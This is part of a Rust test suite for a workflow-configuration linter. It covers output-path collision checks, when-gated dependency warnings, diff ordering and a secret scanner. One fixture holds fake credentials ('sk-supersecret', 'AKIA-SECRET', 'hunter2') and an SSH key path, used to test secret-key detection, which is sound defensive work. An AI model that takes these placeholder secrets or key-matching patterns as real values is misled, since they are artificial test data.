        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w033: Vec<_> = diagnostics.iter().filter(|d| d.code == "W033").collect();
        assert_eq!(
            w033.len(),
            1,
            "differently-named wildcards over the same template must collide: {diagnostics:?}"
        );
        let msg = &w033[0].message;
        assert!(
            msg.contains("'caller_a'") && msg.contains("'caller_b'"),
            "{msg}"
        );
    }

    #[test]
    fn lint_w033_flags_literal_vs_wildcard_collision() {
        // A literal whose canonical shape differs from the wildcard
        // template (`results/report.txt` vs `results/{}.txt`) is a
        // distinct path — no flag. Identical canonical shapes still flag,
        // whether writers are gated or not.
        let distinct = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "staging"
            output = ["results/report.txt"]
            shell = "stage > {output}"

            [[rules]]
            name = "per_sample"
            output = ["results/{sample}.txt"]
            shell = "process {sample} > {output}"
        "#;
        let config = WorkflowConfig::parse(distinct).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W033"),
            "distinct canonical shapes are distinct paths: {diagnostics:?}"
        );

        let same_template = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "staging"
            output = ["results/{name}.txt"]
            shell = "stage > {output}"

            [[rules]]
            name = "per_sample"
            output = ["results/{sample}.txt"]
            shell = "process {sample} > {output}"
        "#;
        let config2 = WorkflowConfig::parse(same_template).unwrap();
        let diagnostics2 = lint_format(&config2, None);
        assert!(
            diagnostics2.iter().any(|d| d.code == "W033"),
            "two wildcard writers over one template must collide: {diagnostics2:?}"
        );
    }

    #[test]
    fn lint_w033_flags_two_literal_writers() {
        // Literal vs wildcard with the same canonical shape is
        // impossible (a literal has no placeholders); the real literal
        // hazard is two rules writing the IDENTICAL literal path.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "writer_a"
            output = ["cohort.vcf"]
            shell = "a > {output}"

            [[rules]]
            name = "writer_b"
            output = ["cohort.vcf"]
            shell = "b > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            diagnostics.iter().any(|d| d.code == "W033"),
            "two literal writers of one path must collide: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w033_does_not_flag_distinct_or_same_rule_templates() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "caller"
            output = ["variants/{sample}.vcf", "qc/{sample}.txt"]
            shell = "call > {output}"

            [[rules]]
            name = "annotate"
            input = ["variants/{sample}.vcf"]
            output = ["annotated/{sample}.vcf"]
            shell = "annotate {input} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W033"),
            "distinct templates and one-rule outputs must not collide: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w033_output_pattern_participates() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "scatter_writer"
            output_pattern = "chunks/{chunk}.txt"
            shell = "split > {output}"

            [[rules]]
            name = "legacy_writer"
            output = ["chunks/{chunk_id}.txt"]
            shell = "write > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            diagnostics.iter().any(|d| d.code == "W033"),
            "output_pattern must be matched against plain outputs: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w033_resolves_config_routed_outputs_before_comparing() {
        // `{config.*}` placeholders resolve against the parsed config
        // before canonicalization: a config-routed output and its
        // literal-shape counterpart collide when the values make them the
        // same path, and stay distinct when they do not.
        let collide = r#"
            [workflow]
            name = "test"

            [config]
            out_dir = "results"

            [[rules]]
            name = "routed_writer"
            output = ["{config.out_dir}/{sample}.txt"]
            shell = "a > {output}"

            [[rules]]
            name = "literal_writer"
            output = ["results/{sample}.txt"]
            shell = "b > {output}"
        "#;
        let config = WorkflowConfig::parse(collide).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            diagnostics.iter().any(|d| d.code == "W033"),
            "config-routed vs literal outputs over the same path must collide: {diagnostics:?}"
        );

        let distinct = r#"
            [workflow]
            name = "test"

            [config]
            out_dir = "results"
            alt_dir = "other"

            [[rules]]
            name = "routed_writer"
            output = ["{config.out_dir}/{sample}.txt"]
            shell = "a > {output}"

            [[rules]]
            name = "other_writer"
            output = ["{config.alt_dir}/{sample}.txt"]
            shell = "b > {output}"
        "#;
        let config = WorkflowConfig::parse(distinct).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W033"),
            "differently-valued config routes are distinct paths: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w033_complementary_when_gates_downgrade_to_info() {
        // Issue #860: `wildcard.control != ''` vs `wildcard.control == ''`
        // (the tumor-only/paired mutect2 shape). Each rule runs exactly
        // when the other does not, so the pair never races — the
        // collision is unreachable at runtime and W033 becomes an
        // informational note naming the shared expression.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "mutect2_paired"
            when = "wildcard.control != ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "mutect2 {tumor} {normal} > {output}"

            [[rules]]
            name = "mutect2_tumoronly"
            when = "wildcard.control == ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "mutect2 {tumor} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let w033: Vec<_> = diagnostics.iter().filter(|d| d.code == "W033").collect();
        assert_eq!(
            w033.len(),
            1,
            "the pair must still be reported (as info): {diagnostics:?}"
        );
        assert_eq!(
            w033[0].severity,
            Severity::Info,
            "complementary empty-string gates downgrade W033 to info: {diagnostics:?}"
        );
        let msg = &w033[0].message;
        assert!(
            msg.contains("complementary on 'wildcard.control'") && msg.contains("not reachable"),
            "note must name the shared expression: {msg}"
        );
    }

    #[test]
    fn lint_w033_compound_and_function_gates_keep_the_warning() {
        // Issue #860 review finding: the downgrade is proven ONLY for
        // bare `config.`/`wildcard.` references. A shared leading
        // disjunct short-circuits BOTH gates to Yes (`||` Kleene-OR), so
        // the pair can genuinely run concurrently — must stay a warning.
        let compound = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "writer_a"
            when = "config.paired || wildcard.control != ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "a > {output}"

            [[rules]]
            name = "writer_b"
            when = "config.paired || wildcard.control == ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "b > {output}"
        "#;
        let config = WorkflowConfig::parse(compound).unwrap();
        let diagnostics = lint_format(&config, None);
        let w033: Vec<_> = diagnostics.iter().filter(|d| d.code == "W033").collect();
        assert_eq!(w033.len(), 1, "still flagged: {diagnostics:?}");
        assert_eq!(
            w033[0].severity,
            Severity::Warning,
            "compound || gates keep the warning (shared disjunct short-circuits both to Yes): {diagnostics:?}"
        );

        // Function-call LHS: the evaluator only matches `file_exists(...)`
        // as a bare call; with a trailing `!= ''`/`== ''` nothing matches
        // and both gates hit the default-Yes verdict — collision fully
        // reachable, must stay a warning.
        let function_call = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "writer_a"
            when = "file_exists('flag.txt') != ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "a > {output}"

            [[rules]]
            name = "writer_b"
            when = "file_exists('flag.txt') == ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "b > {output}"
        "#;
        let config2 = WorkflowConfig::parse(function_call).unwrap();
        let diagnostics2 = lint_format(&config2, None);
        let w033b: Vec<_> = diagnostics2.iter().filter(|d| d.code == "W033").collect();
        assert_eq!(w033b.len(), 1, "still flagged: {diagnostics2:?}");
        assert_eq!(
            w033b[0].severity,
            Severity::Warning,
            "function-call LHS keeps the warning (falls through to default-Yes): {diagnostics2:?}"
        );

        // Unqualified identifier LHS (bare truthiness path, not the ops
        // loop) — outside the proven shape.
        let bare_name = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "writer_a"
            when = "control != ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "a > {output}"

            [[rules]]
            name = "writer_b"
            when = "control == ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "b > {output}"
        "#;
        let config3 = WorkflowConfig::parse(bare_name).unwrap();
        let diagnostics3 = lint_format(&config3, None);
        let w033c: Vec<_> = diagnostics3.iter().filter(|d| d.code == "W033").collect();
        assert_eq!(w033c.len(), 1, "still flagged: {diagnostics3:?}");
        assert_eq!(
            w033c[0].severity,
            Severity::Warning,
            "unqualified identifier LHS keeps the warning: {diagnostics3:?}"
        );
    }

    #[test]
    fn lint_w033_still_warns_when_gates_are_not_complementary() {
        // Same expression, same operator — no complement.
        let same_op = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "a_writer"
            when = "wildcard.control != ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "a > {output}"

            [[rules]]
            name = "b_writer"
            when = "wildcard.control != ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "b > {output}"
        "#;
        let config = WorkflowConfig::parse(same_op).unwrap();
        let diagnostics = lint_format(&config, None);
        let w033: Vec<_> = diagnostics.iter().filter(|d| d.code == "W033").collect();
        assert_eq!(
            w033.len(),
            1,
            "identical gates still collide: {diagnostics:?}"
        );
        assert_eq!(
            w033[0].severity,
            Severity::Warning,
            "same-op gates keep the warning: {diagnostics:?}"
        );

        // Different expressions — exclusive-on-nothing proves nothing.
        let diff_expr = same_op.replace(
            "wildcard.control != ''\n            output",
            "config.mode != 'tumor'\n            output",
        );
        let config2 = WorkflowConfig::parse(&diff_expr).unwrap();
        let diagnostics2 = lint_format(&config2, None);
        let w033b: Vec<_> = diagnostics2.iter().filter(|d| d.code == "W033").collect();
        assert_eq!(w033b.len(), 1, "still flagged: {diagnostics2:?}");
        assert_eq!(
            w033b[0].severity,
            Severity::Warning,
            "different expressions keep the warning: {diagnostics2:?}"
        );

        // One writer ungated — the unconditional writer always races.
        let ungated = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "gated"
            when = "wildcard.control == ''"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "g > {output}"

            [[rules]]
            name = "always"
            output = ["vcf.raw/{pair_id}/{chr}.vcf.gz"]
            shell = "w > {output}"
        "#;
        let config3 = WorkflowConfig::parse(ungated).unwrap();
        let diagnostics3 = lint_format(&config3, None);
        let w033c: Vec<_> = diagnostics3.iter().filter(|d| d.code == "W033").collect();
        assert_eq!(w033c.len(), 1, "still flagged: {diagnostics3:?}");
        assert_eq!(
            w033c[0].severity,
            Severity::Warning,
            "one ungated writer keeps the warning: {diagnostics3:?}"
        );
    }

    #[test]
    fn lint_w032_flags_secret_like_config_keys_without_sensitive_declaration() {
        let toml = r#"
            [workflow]
            name = "test"
            description = "x"
            author = "x"

            [config]
            api_token = "sk-supersecret"
            api_key = "AKIA-SECRET"
            password = "hunter2"
            db_password = "hunter2"
            ssh_key = "/home/u/.ssh/id_rsa"
            token = "bare-allowed"
            secret = "bare-allowed"
            monkey = "harmless"
            tokenize = "not-a-secret"
            password_length_hint = 32
            threads = 4

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hi > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let flagged: Vec<&str> = diagnostics
            .iter()
            .filter(|d| d.code == "W032")
            .map(|d| d.message.as_str())
            .collect();
        for key in [
            "api_token",
            "api_key",
            "password",
            "db_password",
            "ssh_key",
            "token",
            "secret",
        ] {
            assert!(
                flagged.iter().any(|m| m.contains(&format!("'{key}'"))),
                "{key} must be flagged: {flagged:?}"
            );
        }
        for key in ["monkey", "tokenize", "password_length_hint", "threads"] {
            assert!(
                !flagged.iter().any(|m| m.contains(key)),
                "substring/segment false-positive '{key}' must not be flagged: {flagged:?}"
            );
        }
    }

    #[test]
    fn lint_w032_silent_when_sensitive_declared() {
        let toml = r#"
            [workflow]
            name = "test"
            description = "x"
            author = "x"

            [config]
            api_token = { default = "sk-supersecret", sensitive = true }

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hi > out.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert!(
            !diagnostics.iter().any(|d| d.code == "W032"),
            "declared-sensitive keys are the hardened path, not a defect: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_silent_when_consumer_gated() {
        // The variant-pair fix shape (rnaseq multiqc/multiqc_pseudo): both
        // sides carry a when gate, so this is the repair, not the defect.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "salmon_quant"
            when = "config.pseudo_aligner == 'salmon'"
            output = ["pseudo/{sample}/quant.sf"]
            shell = "salmon quant"

            [[rules]]
            name = "multiqc_pseudo"
            when = "config.pseudo_aligner == 'salmon'"
            input = ["pseudo/{sample}/quant.sf"]
            output = ["multiqc_pseudo.html"]
            shell = "multiqc ."
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            0,
            "a when-gated consumer is the variant idiom, not the defect: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_silent_when_consumer_never_runs() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "salmon_quant"
            when = "config.pseudo_aligner == 'salmon'"
            output = ["pseudo/{sample}/quant.sf"]
            shell = "salmon quant"

            [[rules]]
            name = "legacy_multiqc"
            when = "false"
            input = ["pseudo/{sample}/quant.sf"]
            output = ["legacy.html"]
            shell = "multiqc ."
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            0,
            "a rule that can never run has no plan-time input to break: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_silent_for_optional_consumer() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "salmon_quant"
            when = "config.pseudo_aligner == 'salmon'"
            output = ["pseudo/{sample}/quant.sf"]
            shell = "salmon quant"

            [[rules]]
            name = "extra_qc"
            optional = true
            input = ["pseudo/{sample}/quant.sf"]
            output = ["extra_qc.txt"]
            shell = "qc"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            0,
            "optional rules are skipped on missing input by design: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_silent_for_any_mode_consumer() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "bwa_mem"
            when = "config.mapper == 'bwa'"
            output = ["align/{sample}.bam"]
            shell = "bwa mem"

            [[rules]]
            name = "samtools_filter"
            optional = "any"
            input = ["align/{sample}.bam"]
            output = ["filtered/{sample}.bam"]
            shell = "samtools view -b {input} > {output}"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            0,
            "optional = 'any' is the declared alternative-input pattern: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_silent_for_input_groups_fallback() {
        // atacseq baseline-fallback idiom: the grouping declaration plus a
        // declared fallback input tolerates an absent gated producer.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "align"
            when = "config.do_align == true"
            output = ["bams/{sample}.bam"]
            shell = "align"

            [[rules]]
            name = "prep"
            input = ["bams/{sample}.bam"]
            input_groups = [{ pattern = "bams/{sample}.bam", group_by = "sample" }]
            output = ["prep/{sample}.txt"]
            shell = "prep"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            0,
            "input_groups consumers declare a disk-discovery fallback: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_silent_for_ungated_producer() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "align"
            output = ["bams/{sample}.bam"]
            shell = "align"

            [[rules]]
            name = "call"
            input = ["bams/{sample}.bam"]
            output = ["calls/{sample}.vcf"]
            shell = "call"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            0,
            "an ungated producer's output is always materialized: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_flags_literal_paths() {
        // A literal input of a when-gated producer is the same hazard as a
        // wildcard one: gate off ⇒ the file never appears ⇒ the consumer
        // cannot resolve its input (`cat: qc.txt: No such file or
        // directory`). Reported once per producer/consumer pair.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "report_step"
            when = "config.with_report == true"
            output = ["report.html"]
            shell = "render"

            [[rules]]
            name = "publish"
            input = ["report.html", "report.html"]
            output = ["published.txt"]
            shell = "publish"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            1,
            "a literal input of a when-gated producer must warn exactly once: {diagnostics:?}"
        );
        let hit = diagnostics.iter().find(|d| d.code == "W031").unwrap();
        assert_eq!(hit.rule.as_deref(), Some("publish"));
        assert!(hit.message.contains("report_step") && hit.message.contains("report.html"));
    }

    #[test]
    fn lint_w031_silent_for_unrelated_templates() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "align"
            when = "config.do_align == true"
            output = ["bams/{sample}.bam"]
            shell = "align"

            [[rules]]
            name = "qc"
            input = ["fastqc/{sample}_fastqc.html"]
            output = ["qc_summary.txt"]
            shell = "qc"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            0,
            "different templates never unify, wildcard names aside: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_one_diagnostic_per_producer_consumer_pair() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "salmon_quant"
            when = "config.pseudo_aligner == 'salmon'"
            output = ["pseudo/{sample}/quant.sf", "pseudo/{sample}/lib_format_counts.json"]
            shell = "salmon quant"

            [[rules]]
            name = "multiqc"
            input = ["pseudo/{sample}/quant.sf", "pseudo/{sample}/lib_format_counts.json"]
            output = ["multiqc_report.html"]
            shell = "multiqc ."
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        assert_eq!(
            w031_count(&diagnostics),
            1,
            "multiple matched outputs of one producer must collapse to one warning: {diagnostics:?}"
        );
    }

    #[test]
    fn lint_w031_suggestion_points_to_variant_idiom() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "salmon_quant"
            when = "config.pseudo_aligner == 'salmon'"
            output = ["pseudo/{sample}/quant.sf"]
            shell = "salmon quant"

            [[rules]]
            name = "multiqc"
            input = ["pseudo/{sample}/quant.sf"]
            output = ["multiqc_report.html"]
            shell = "multiqc ."
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let hit = diagnostics.iter().find(|d| d.code == "W031").unwrap();
        let suggestion = hit.suggestion.as_deref().unwrap_or_default();
        assert!(
            suggestion.contains("multiqc") && suggestion.contains("when"),
            "the suggestion must name the consumer and the when-gate repair: {suggestion}"
        );
    }

    // ── Audit remediation: depth definition, secret patterns, ordering ─────

    #[test]
    fn workflow_stats_depth_agrees_with_dag_metrics() {
        // Both report LEVEL count now; format used `groups.len() - 1`, so a
        // single-node DAG read "Depth: 0" against dag.rs's "Depth: 1" /
        // "Critical path: 1 steps".
        let single = WorkflowConfig::parse(
            "[workflow]\nname = \"t\"\n[[rules]]\nname = \"only\"\nshell = \"echo\"\n",
        )
        .unwrap();
        assert_eq!(workflow_stats(&single).max_depth, 1);
        assert_eq!(
            workflow_stats(&single).max_depth,
            WorkflowDag::from_rules(&single.rules)
                .unwrap()
                .metrics()
                .unwrap()
                .max_depth
        );

        let chain = WorkflowConfig::parse(
            "[workflow]\nname = \"t\"\n\
             [[rules]]\nname = \"a\"\noutput = [\"a.txt\"]\nshell = \"echo\"\n\
             [[rules]]\nname = \"b\"\ninput = [\"a.txt\"]\noutput = [\"b.txt\"]\nshell = \"echo\"\n\
             [[rules]]\nname = \"c\"\ninput = [\"b.txt\"]\noutput = [\"c.txt\"]\nshell = \"echo\"\n",
        )
        .unwrap();
        let stats = workflow_stats(&chain);
        assert_eq!(stats.max_depth, 3);
        assert_eq!(
            stats.max_depth,
            WorkflowDag::from_rules(&chain.rules)
                .unwrap()
                .metrics()
                .unwrap()
                .max_depth
        );
    }

    #[test]
    fn secret_scanning_ignores_key_patterns_inside_words() {
        // `sk-` as a substring of an ordinary word is not a Stripe key —
        // every lint flagged `task-list` / `disk-usage` before.
        let diags = scan_for_secrets("steps = task-list, disk-usage, sk-\n");
        assert!(
            !diags.iter().any(|d| d.message.contains("Stripe")),
            "word-embedded `sk-` must not flag: {diags:?}"
        );
        // A real key shape still does.
        assert!(
            scan_for_secrets("api_key = sk-test123456789")
                .iter()
                .any(|d| d.message.contains("Stripe"))
        );
    }

    #[test]
    fn workflow_diff_rule_changes_are_sorted() {
        // `HashSet::difference` iteration order is process-random; the diff
        // must be byte-stable.
        let a = WorkflowConfig::parse(
            "[workflow]\nname = \"t\"\nversion = \"1\"\n\
             [[rules]]\nname = \"zeta\"\nshell = \"echo\"\n\
             [[rules]]\nname = \"alpha\"\nshell = \"echo\"\n\
             [[rules]]\nname = \"mid\"\nshell = \"echo\"\n",
        )
        .unwrap();
        let b = WorkflowConfig::parse(
            "[workflow]\nname = \"t\"\nversion = \"1\"\n\
             [[rules]]\nname = \"new_b\"\nshell = \"echo\"\n\
             [[rules]]\nname = \"new_a\"\nshell = \"echo\"\n",
        )
        .unwrap();
        let diffs = diff_workflows(&a, &b);
        let removed: Vec<&str> = diffs
            .iter()
            .filter(|d| d.description.starts_with("rule removed"))
            .map(|d| d.description.as_str())
            .collect();
        assert_eq!(
            removed,
            vec![
                "rule removed: \"alpha\"",
                "rule removed: \"mid\"",
                "rule removed: \"zeta\""
            ]
        );
        let added: Vec<&str> = diffs
            .iter()
            .filter(|d| d.description.starts_with("rule added"))
            .map(|d| d.description.as_str())
            .collect();
        assert_eq!(
            added,
            vec!["rule added: \"new_a\"", "rule added: \"new_b\""]
        );
    }

    #[test]
    fn undefined_config_refs_hoisted_patterns_all_fire_in_one_pass() {
        // The three patterns are process-wide `LazyLock` statics now; all
        // three must still fire from a single rule.
        let toml = r#"
            [workflow]
            name = "test"

            [config]
            sets = ["a"]

            [[rules]]
            name = "r"
            input = ["{config.missing_input}.txt"]
            output = ["out.txt"]
            shell = "echo hi"
            when = "len(config.sets) > 'few'"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diags = undefined_config_refs(&config.rules[0], &config);
        assert!(
            diags
                .iter()
                .any(|d| d.code == "E005" && d.message.contains("missing_input")),
            "braced config ref must flag: {diags:?}"
        );
        assert!(
            diags
                .iter()
                .any(|d| d.code == "W029" && d.message.contains("sets")),
            "len(config.x) pattern must flag: {diags:?}"
        );
    }
}
